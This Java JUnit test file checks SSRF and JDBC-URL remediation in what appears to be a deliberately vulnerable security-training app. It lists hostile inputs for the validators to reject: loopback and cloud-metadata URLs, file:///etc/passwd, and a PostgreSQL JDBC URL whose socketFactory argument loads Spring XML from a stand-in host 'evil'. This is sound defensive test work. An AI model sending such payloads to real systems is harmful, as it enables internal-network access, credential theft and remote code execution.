package org.joychou.security;

import org.joychou.security.ssrf.SSRFChecker;
import org.joychou.security.ssrf.SSRFException;
import org.joychou.util.HttpUtils;
import org.junit.Test;

import java.net.HttpURLConnection;
import java.util.Base64;

import static org.junit.Assert.assertEquals;
import static org.junit.Assert.assertFalse;
import static org.junit.Assert.assertTrue;
import static org.junit.Assert.fail;

public class RemediationSsrfTest {

    private static final String[] BLOCKED = {
            "http://127.0.0.1/",
            "http://localhost:8080/",
            "http://169.254.169.254/latest/meta-data/",
            "http://10.0.0.1/",
            "http://192.168.1.1/",
            "http://172.16.0.1/",
            "http://0.0.0.0/",
            "http://[::1]/",
            "http://[fd00::1]/",
            "http://100.64.0.1/",
            "file:///etc/passwd",
            "ftp://93.184.216.34/",
            "jar:http://93.184.216.34/a.jar!/",
            "http://user@127.0.0.1/",
            "http:///nohost",
            "not a url",
    };

    @Test
    public void internalAndNonHttpUrlsAreRejected() {
        for (String url : BLOCKED) {
            try {
                SSRFChecker.validateOutboundUrl(url);
                fail("must be rejected: " + url);
            } catch (SSRFException expected) {
                // ok
            }
        }
        try {
            SSRFChecker.validateOutboundUrl(null);
            fail("null must be rejected");
        } catch (SSRFException expected) {
            // ok
        }
    }

    @Test
    public void publicHttpUrlsAreAccepted() {
        assertEquals("93.184.216.34", SSRFChecker.validateOutboundUrl("http://93.184.216.34/a").getHost());
        assertEquals("https", SSRFChecker.validateOutboundUrl("https://93.184.216.34:8443/").getScheme());
    }

    @Test
    public void httpUtilsRejectsInternalUrlsWithoutConnecting() {
        assertTrue(HttpUtils.URLConnection("http://127.0.0.1:1/").contains("SSRF check failed"));
        assertTrue(HttpUtils.HttpURLConnection("http://169.254.169.254/").contains("SSRF check failed"));
        assertTrue(HttpUtils.request("http://10.0.0.1/").contains("SSRF check failed"));
        assertTrue(HttpUtils.httpClient("file:///etc/passwd").contains("SSRF check failed"));
        assertTrue(HttpUtils.commonHttpClient("http://192.168.0.1/").contains("SSRF check failed"));
        assertTrue(HttpUtils.Jsoup("http://127.0.0.1/").contains("SSRF check failed"));
        assertTrue(HttpUtils.HttpAsyncClients("http://localhost/").contains("SSRF check failed"));
    }

    @Test
    public void okhttpRejectsInternalUrl() throws Exception {
        assertTrue(HttpUtils.okhttp("http://[::1]/").contains("SSRF check failed"));
    }

    @Test
    public void connectionsDoNotFollowRedirects() throws Exception {
        HttpURLConnection conn = HttpUtils.openConnectionNoRedirect("http://93.184.216.34/");
        assertFalse(conn.getInstanceFollowRedirects());
    }

    @Test
    public void checkSSRFRejectsInternalUrl() {
        assertFalse(SSRFChecker.checkSSRF("http://127.0.0.1:1/", 10));
        assertFalse(SSRFChecker.checkSSRF("file:///etc/passwd", 10));
    }

    private static String b64(String s) {
        return Base64.getEncoder().encodeToString(s.getBytes());
    }

    @Test
    public void jdbcUrlsAreRestricted() throws Exception {
        String[] bad = {
                "jdbc:postgresql://127.0.0.1:5432/test",
                "jdbc:postgresql://169.254.169.254/test",
                "jdbc:postgresql://93.184.216.34/test?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://evil/x.xml",
                "jdbc:postgresql://93.184.216.34/test?loggerFile=x",
                "jdbc:mysql://93.184.216.34/test",
                "jdbc:postgresql:///test",
        };
        for (String u : bad) {
            try {
                org.joychou.controller.Jdbc.checkJdbcUrl(u, "postgresql");
                fail("must be rejected: " + u);
            } catch (SSRFException expected) {
                // ok
            }
        }
        try {
            new org.joychou.controller.Jdbc().postgresql(b64("jdbc:postgresql://127.0.0.1/test"));
            fail("must be rejected");
        } catch (SSRFException expected) {
            // ok
        }
        assertEquals("jdbc:postgresql://93.184.216.34:5432/test",
                org.joychou.controller.Jdbc.checkJdbcUrl("jdbc:postgresql://93.184.216.34:5432/test", "postgresql"));
        assertEquals("jdbc:db2://93.184.216.34:50000/sample",
                org.joychou.controller.Jdbc.checkJdbcUrl("jdbc:db2://93.184.216.34:50000/sample", "db2"));
    }
}
